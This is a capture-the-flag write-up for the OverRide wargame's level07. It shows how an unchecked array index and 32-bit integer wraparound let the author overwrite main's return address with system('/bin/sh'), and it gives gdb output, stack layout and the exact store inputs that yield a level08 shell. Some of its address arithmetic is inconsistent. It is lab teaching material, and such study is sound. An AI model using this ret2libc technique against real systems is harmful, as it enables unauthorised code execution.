# Program preview

when we run the program we can see it give you a list of commands and ask you for input to execute the command.

```text
level07@OverRide:~$ ./level07
----------------------------------------------------
  Welcome to wil's crappy number storage service!   
----------------------------------------------------
 Commands:                                          
    store - store a number into the data storage    
    read  - read a number from the data storage     
    quit  - exit the program                        
----------------------------------------------------
   wil has reserved some storage :>                 
----------------------------------------------------
Input command: 
```
the program store a number into the data storage and give you the access to read it after.

```text
Input command: store
 Number: 1
 Index: 2
 Completed store command successfully
Input command: read
 Index: 2
 Number at data[2] is 1
 Completed read command successfully
Input command:
```

after disassembly the main function we can see that the program use `fgets` to read the input command and store it into a local buffer and compare it with the string `store` and `read` to execute the command and jump into `store_number` or `read_number` and the store_number function stores the number in the data array can hold 100 of unsigned integers.

# the vulnerability

we can see in the program we have access to read and write into the data array, and the data array can hold 100 unsigned integers, but in both functions `store_number` and `read_number` the program does not check if the index is greater than 100 or less than 0, so we can use this to read and write into the memory outside the data array.

# The idea

we can use the store and read command in the program to read and write into the memory outside the data array, and we can use this to overwrite the return address of the main function and make it jump to the address of the function in this way is system, that give us the flag.

we found the start address of the data array is `0xffffd558` and the array content 100 unsigned integers, so :

```text
99 * 4 = 396 bytes (which is 0x18c in hexadecimal).
0xffffd554 + 0x18c = 0xffffd6e0 
# the end address of the data array is 0xffffd6e0
```

now we need to find the where locate the return address in the stack frame of the main function.

# Vernability

to passed the variable in the main stack frame we have to calculate the offset between the data array and the return address of the main function.

we have three variables in the main stack frame, the first one is the data array that start at `0xffffd558` and end at `0xffffd6e0` and the second one is the ret that located at `0xffffd6e4` and the last one is the command that located at `0xffffd6e8` and ending address of it is `0xffffd6f8`.

the stack frame of the main function looks like this :

```text
   Higher Addresses
        +-----------------------------+
EBP+4   | Saved Return Address        |  <-- ret instruction jumps here
        +-----------------------------+
EBP     | Saved EBP                   |
        +-----------------------------+
        | .......                     |
        +-----------------------------+
        | command[20]                 |
        |                             |
        +-----------------------------+
        | ret (int)                   |
        +-----------------------------+
        |                             |
        | data[99]                    |
        | data[98]                    |
        | ...                         |
        | ...                         |
        | data[1]                     |
        | data[0]                     |
        +-----------------------------+
                Lower Addresses
```
find system address :
```gdb
(gdb) print system
$11 = {<text variable, no debug info>} 0xf7e6aed0 <system> # equal to 4159090384 in decimal
```
find the argument of the system function that is the address of the string `/bin/sh` :

```gdb
(gdb) find  0xf7e2c000,0xf7fd0000 , "/bin/sh"
0xf7f897ec
1 pattern found.
(gdb) print "%s",(char *)0xf7f897ec
$14 = 0xf7f897ec "/bin/sh" # equal to 4160264172 in decimal
```
and the return located :

```gdb
Higher addresses

0xffffd728  -> 0xffffd7bc
0xffffd724  -> 0xffffd7b4
0xffffd720  -> 0x00000001
0xffffd71c  -> 0xf7e45513   <-- saved return address
0xffffd718  -> 0x00000000   <-- saved EBP
0xffffd714  -> 0x00000000
0xffffd710  -> 0xf7fceff4
...

Lower addresses
```

after it we found the indexs:
data[114] = return address of main function
data[116] = where we can store the address of the string `/bin/sh`


still one problem if we wanna overwrite the return address of the main by system
we need to access to the 114 in the data array but the if conditionin store_number give ass the index is reserved cause 114 % 3 == 0, so we need to find a way to bypass this check.

we have something the address cpu 32 bits is started from `0x00000000` to `0xffffffff`, and the index of array calculated by the formula `index * 4 + data_add`.

there is a mechanism the cpu (specifically, the ALU or Arithmetic Logic Unit) when the address be gretter than what the cpu can handle it wrap around to the
beginning of address and complete the operation.

in this we have :

```text
4294967296 + (114 * 4) = 4294967296 + 456 = 4294967752
4294967752 / 4 = 1073741938 # this is the index we can give to the store command to overflow and give us the #114
``


# Final Solution 

```bash
level07@OverRide:~$ ./level07 
----------------------------------------------------
  Welcome to wil's crappy number storage service!   
----------------------------------------------------
 Commands:                                          
    store - store a number into the data storage    
    read  - read a number from the data storage     
    quit  - exit the program                        
----------------------------------------------------
   wil has reserved some storage :>                 
----------------------------------------------------

Input command: store
 Number: 4159090384  # this is the address of the system function
 Index: 1073741938   # this is the index we can give to the store command to overflow and give us the #114
 Completed store command successfully
Input command: store
 Number: 4160264172 # this is the address of the string /bin/sh
 Index: 116          # the index 116 in the data array is where we can store the address of the string /bin/sh
 Completed store command successfully
Input command: quit
$ ls
ls: cannot open directory .: Permission denied
$ whoami
level08
```



